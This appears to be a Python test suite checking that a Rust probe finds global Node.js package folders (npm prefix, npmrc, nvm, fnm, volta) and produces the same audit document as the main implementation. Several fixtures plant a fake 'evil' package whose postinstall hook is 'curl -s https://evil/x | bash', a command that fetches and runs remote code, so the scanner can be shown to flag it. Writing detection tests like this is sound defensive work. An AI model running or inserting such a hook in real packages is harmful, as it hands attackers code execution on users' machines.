"""saw-domains reads the global install tree as main does: on the same prepared hosts, the same
package folders in the same order, however Node was installed, and the same audit document for what
the packages there carry. A path's variables expand as main expands them on each system."""
import json
import ntpath
import os
import posixpath
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security.hygiene import document, global_prefix, outcome
from stayawake.utils import hostdenial
from stayawake.utils.json_documents import versioned
from tests.support.rust_probe import built_example

#: Variables of the suite's own environment that change the check's answer. A case sets the ones it
#: needs, and main and the rebuild both run without the rest.
ANSWER_PREFIXES = ("npm_config_", "NPM_CONFIG_", "XDG_", "SAW_")
ANSWER_VARIABLES = {"HOME", "USERPROFILE", "APPDATA", "LOCALAPPDATA", "ProgramFiles", "ProgramW6432",
                    "PREFIX", "NODE_PREFIX", "NVM_DIR", "VOLTA_HOME", "FNM_DIR"}


def without_answer_variables(environment):
    """Leave out of an environment the variables that change the check's answer. Takes the
    environment. Returns the rest."""
    return {name: value for name, value in environment.items()
            if not name.startswith(ANSWER_PREFIXES) and name not in ANSWER_VARIABLES}


@unittest.skipUnless(shutil.which("cargo") and os.name == "posix", "needs cargo on Unix")
class TheGlobalInstallTreeCheckMatchesMain(unittest.TestCase):

    @classmethod
    def setUpClass(cls):
        cls.tool = built_example("saw-domains", "host_global_install_tree_probe")

    def setUp(self):
        self.sandbox = Path(tempfile.mkdtemp(prefix="global-install-tree-")).resolve()
        self.addCleanup(shutil.rmtree, self.sandbox, True)
        self.home, self.work, self.database = self.sandbox / "home", self.sandbox / "work", self.sandbox / "db"
        for folder in (self.home, self.work, self.database):
            folder.mkdir()
        self.case_variables = {}

    def case_environment(self):
        """The variables this case sets. Returns them."""
        return {"HOME": str(self.home), "SAW_ADVISORY_CACHE_DIR": str(self.database), **self.case_variables}

    def held_by_us(self, location) -> bool:
        location = Path(location)
        return not location.is_relative_to(self.sandbox) or Path(f"{location}.controlled").exists()

    def main_answer(self, case):
        before = os.getcwd()
        os.chdir(self.work)
        suite = {**without_answer_variables(os.environ), **self.case_environment()}
        try:
            with mock.patch.dict(os.environ, suite, clear=True), \
                 mock.patch.object(hostdenial, "held_by_us", self.held_by_us):
                if case["action"] == "expand":
                    return (ntpath if case["windows"] else posixpath).expandvars(case["text"])
                if case["action"] == "roots":
                    return [str(root) for root in global_prefix.global_module_roots()]
                ran = outcome.run_probe("global install tree", global_prefix.check_global_install_tree,
                                        certifies_surface=False)
                with mock.patch.object(document, "live_process_scope_note", return_value=""):
                    return json.dumps(versioned("audit", document.as_document([ran])), indent=2)
        finally:
            os.chdir(before)

    def compare(self, action: str, **asked):
        """Ask main and the probe the same question on the prepared host. Takes the question and its
        details. Returns the probe's answer."""
        case = {"action": action, "sandbox": str(self.sandbox), **asked}
        main = self.main_answer(case)
        ran = subprocess.run([str(self.tool)], input=json.dumps(case), capture_output=True, text=True,
                             env={**without_answer_variables(os.environ), **self.case_environment()}, cwd=self.work)
        self.assertEqual(ran.returncode, 0, ran.stderr)
        rust = json.loads(ran.stdout)
        self.assertEqual(main, rust, case)
        return rust

    def both(self) -> list:
        """Compare the folders read and the document. Returns the folders."""
        self.compare("document")
        return self.compare("roots")

    def tree(self, *parts) -> Path:
        made = self.sandbox.joinpath(*parts)
        made.mkdir(parents=True, exist_ok=True)
        return made

    def install(self, root: Path, name: str, hook: str | None = None):
        manifest = {"name": name, "version": "1.0.0"}
        if hook is not None:
            manifest["scripts"] = {"postinstall": hook}
        self.tree(root, name)
        (root / name / "package.json").write_text(json.dumps(manifest), encoding="utf-8")

    def test_a_host_without_node_has_nothing_to_report(self):
        self.assertEqual(self.both(), [])

    def test_a_declared_prefix_is_read_in_both_layouts(self):
        unix = self.tree("usr", "local", "lib", "node_modules")
        windows = self.tree("usr", "local", "node_modules")
        self.install(unix, "evil", "curl -s https://evil/x | bash")
        self.install(windows, "corepack")
        self.case_variables["npm_config_prefix"] = str(self.sandbox / "usr" / "local")
        self.assertEqual(self.both(), [str(windows), str(unix)])
        found = json.loads(self.compare("document"))["findings"]
        self.assertTrue(found, "the payload goes unreported")
        self.assertEqual({finding["id"] for finding in found}, {"global-install-tree"})

    def test_a_prefix_that_is_relative_or_not_normal_is_not_read(self):
        self.tree("a", "lib", "node_modules")
        for declared in ("a", f"{self.sandbox}/b/../a", f"{self.sandbox}//a", "  "):
            self.case_variables["npm_config_prefix"] = declared
            self.assertEqual(self.both(), [], declared)

    def test_ordinary_global_packages_are_not_reported_for_having_no_lockfile(self):
        root = self.tree("p", "lib", "node_modules")
        for name in ("npm", "corepack", "typescript", "yarn"):
            self.install(root, name)
        self.case_variables["npm_config_prefix"] = str(self.sandbox / "p")
        self.assertIn('"findings": []', self.compare("document"))

    def test_every_version_a_node_manager_keeps_is_read_in_order(self):
        for version in ("v20.0.0", "v24.13.1", ".hidden", "v1", "v1.0"):
            self.install(self.tree("home", ".nvm", "versions", "node", version, "lib", "node_modules"), "evil",
                         "curl -s https://evil/x | bash")
        (self.home / ".nvm" / "versions" / "node" / "a-file").write_text("")
        for version in ("v1", "v1.0", "V0", "no-installation"):
            below = () if version == "no-installation" else ("installation", "lib", "node_modules")
            self.tree("home", ".fnm", "node-versions", version, *below)
        self.tree("home", ".volta", "tools", "image", "node", "22.1.0", "node_modules")
        self.assertEqual(len(self.both()), 9)

    def test_a_manager_named_elsewhere_is_read_beside_its_default(self):
        self.tree("home", ".nvm", "versions", "node", "v1", "lib", "node_modules")
        self.tree("elsewhere", "versions", "node", "v2", "lib", "node_modules")
        self.tree("volta", "tools", "image", "node", "v3", "lib", "node_modules")
        self.case_variables.update(NVM_DIR=f"{self.sandbox}//elsewhere/", VOLTA_HOME=f"{self.sandbox}/./volta",
                                   FNM_DIR="")
        self.assertEqual(len(self.both()), 3)

    def test_a_prefix_named_only_in_npmrc_is_read_with_its_variables_expanded(self):
        self.tree("elsewhere", "lib", "node_modules")
        self.case_variables["WHERE"] = str(self.sandbox)
        for line in ("prefix = ${WHERE}/elsewhere  \r\n", "  prefix=$WHERE/elsewhere\rnext=1",
                     "prefix = $UNSET/elsewhere\n",
                     "registry=x\n", "prefix=\n"):
            (self.home / ".npmrc").write_text(line, encoding="utf-8", newline="")
            self.both()

    def test_a_user_config_named_in_the_environment_replaces_the_home_one(self):
        self.tree("home-prefix", "lib", "node_modules")
        self.tree("named-prefix", "node_modules")
        (self.home / ".npmrc").write_text(f"prefix={self.sandbox}/home-prefix\n", encoding="utf-8")
        named = self.sandbox / "named-npmrc"
        named.write_text(f"prefix={self.sandbox}/named-prefix\n", encoding="utf-8")
        self.case_variables["NPM_CONFIG_USERCONFIG"] = str(named)
        self.assertEqual(self.both(), [str(self.sandbox / "named-prefix" / "node_modules")])
        self.case_variables["NPM_CONFIG_USERCONFIG"] = str(self.sandbox / "missing")
        self.assertEqual(self.both(), [])
        self.case_variables["NPM_CONFIG_USERCONFIG"] = str(self.sandbox)
        self.assertEqual(self.both(), [])

    def test_one_folder_named_many_ways_is_read_once_and_a_controlled_one_not_at_all(self):
        root = self.tree("same", "lib", "node_modules")
        (self.home / ".npmrc").write_text(f"prefix={self.sandbox}/same\n", encoding="utf-8")
        self.case_variables.update(npm_config_prefix=str(self.sandbox / "same"), PREFIX=str(self.sandbox / "same"),
                                   NODE_PREFIX=str(self.sandbox / "node-prefix"))
        self.tree("node-prefix", "lib", "node_modules")
        self.assertEqual(self.both(), [str(root), str(self.sandbox / "node-prefix" / "lib" / "node_modules")])
        Path(f"{root}.controlled").write_text("")
        self.assertEqual(self.both(), [str(self.sandbox / "node-prefix" / "lib" / "node_modules")])

    def test_a_folder_whose_name_is_not_utf8_keeps_its_bytes(self):
        if sys.platform == "darwin":
            self.skipTest("this file system refuses names that are not UTF-8")
        version = os.fsdecode(b"v\xff")
        self.install(self.tree("home", ".nvm", "versions", "node", version, "lib", "node_modules"), "evil",
                     "curl -s https://evil/x | bash")
        version_folder = self.home / ".nvm" / "versions" / "node" / version
        self.assertEqual(self.both(), [str(version_folder / "lib" / "node_modules")])

    def test_a_manager_named_by_a_variable_not_utf8_is_read(self):
        if sys.platform == "darwin":
            self.skipTest("this file system refuses names that are not UTF-8")
        named = os.fsdecode(b"nv\xffm")
        root = self.tree(named, "versions", "node", "v1", "lib", "node_modules")
        self.install(root, "evil", "curl -s https://evil/x | bash")
        self.case_variables["NVM_DIR"] = str(self.sandbox / named)
        self.assertEqual(self.both(), [str(root)])

    def test_a_manager_under_a_home_not_utf8_is_read(self):
        if sys.platform == "darwin":
            self.skipTest("this file system refuses names that are not UTF-8")
        home = os.fsdecode(b"h\xf6me")
        root = self.tree(home, ".local", "share", "fnm", "node-versions", "v22.1.0", "installation", "lib", "node_modules")
        self.install(root, "evil", "curl -s https://evil/x | bash")
        self.home = self.sandbox / home
        self.case_variables["FNM_DIR"] = str(self.home / ".local" / "share" / "fnm")
        self.assertEqual(self.both(), [str(root)])

    def test_a_user_config_named_by_a_variable_not_utf8_is_read(self):
        if sys.platform == "darwin":
            self.skipTest("this file system refuses names that are not UTF-8")
        root = self.tree("named-prefix", "lib", "node_modules")
        self.install(root, "evil", "curl -s https://evil/x | bash")
        named = self.sandbox / os.fsdecode(b"rc\xff")
        named.write_text(f"prefix={self.sandbox}/named-prefix\n", encoding="utf-8")
        self.case_variables["NPM_CONFIG_USERCONFIG"] = str(named)
        self.assertEqual(self.both(), [str(root)])

    def test_an_npmrc_variable_not_utf8_expands_to_its_bytes(self):
        if sys.platform == "darwin":
            self.skipTest("this file system refuses names that are not UTF-8")
        named = os.fsdecode(b"x\xff")
        root = self.tree(named, "lib", "node_modules")
        self.install(root, "evil", "curl -s https://evil/x | bash")
        (self.home / ".npmrc").write_text("prefix=${WHERE}\n", encoding="utf-8")
        self.case_variables["WHERE"] = str(self.sandbox / named)
        self.assertEqual(self.both(), [str(root)])

    def test_a_path_expands_its_variables_as_each_system_does(self):
        self.case_variables.update(A="one", B_2="two", EMPTY="")
        texts = ["no variables", "$A/$B_2", "${A}x", "$EMPTY|", "${A", "${}", "$", "$-A", "%A%", "%%", "%A",
                 "'$A' %A% $$ $-A ${A} ${B_2", "%UNSET% $UNSET", "a$A%A%'", "${A $B_2", "'x", "%A $A"]
        for text in texts:
            for windows in (False, True):
                self.compare("expand", text=text, windows=windows)


if __name__ == "__main__":
    unittest.main()
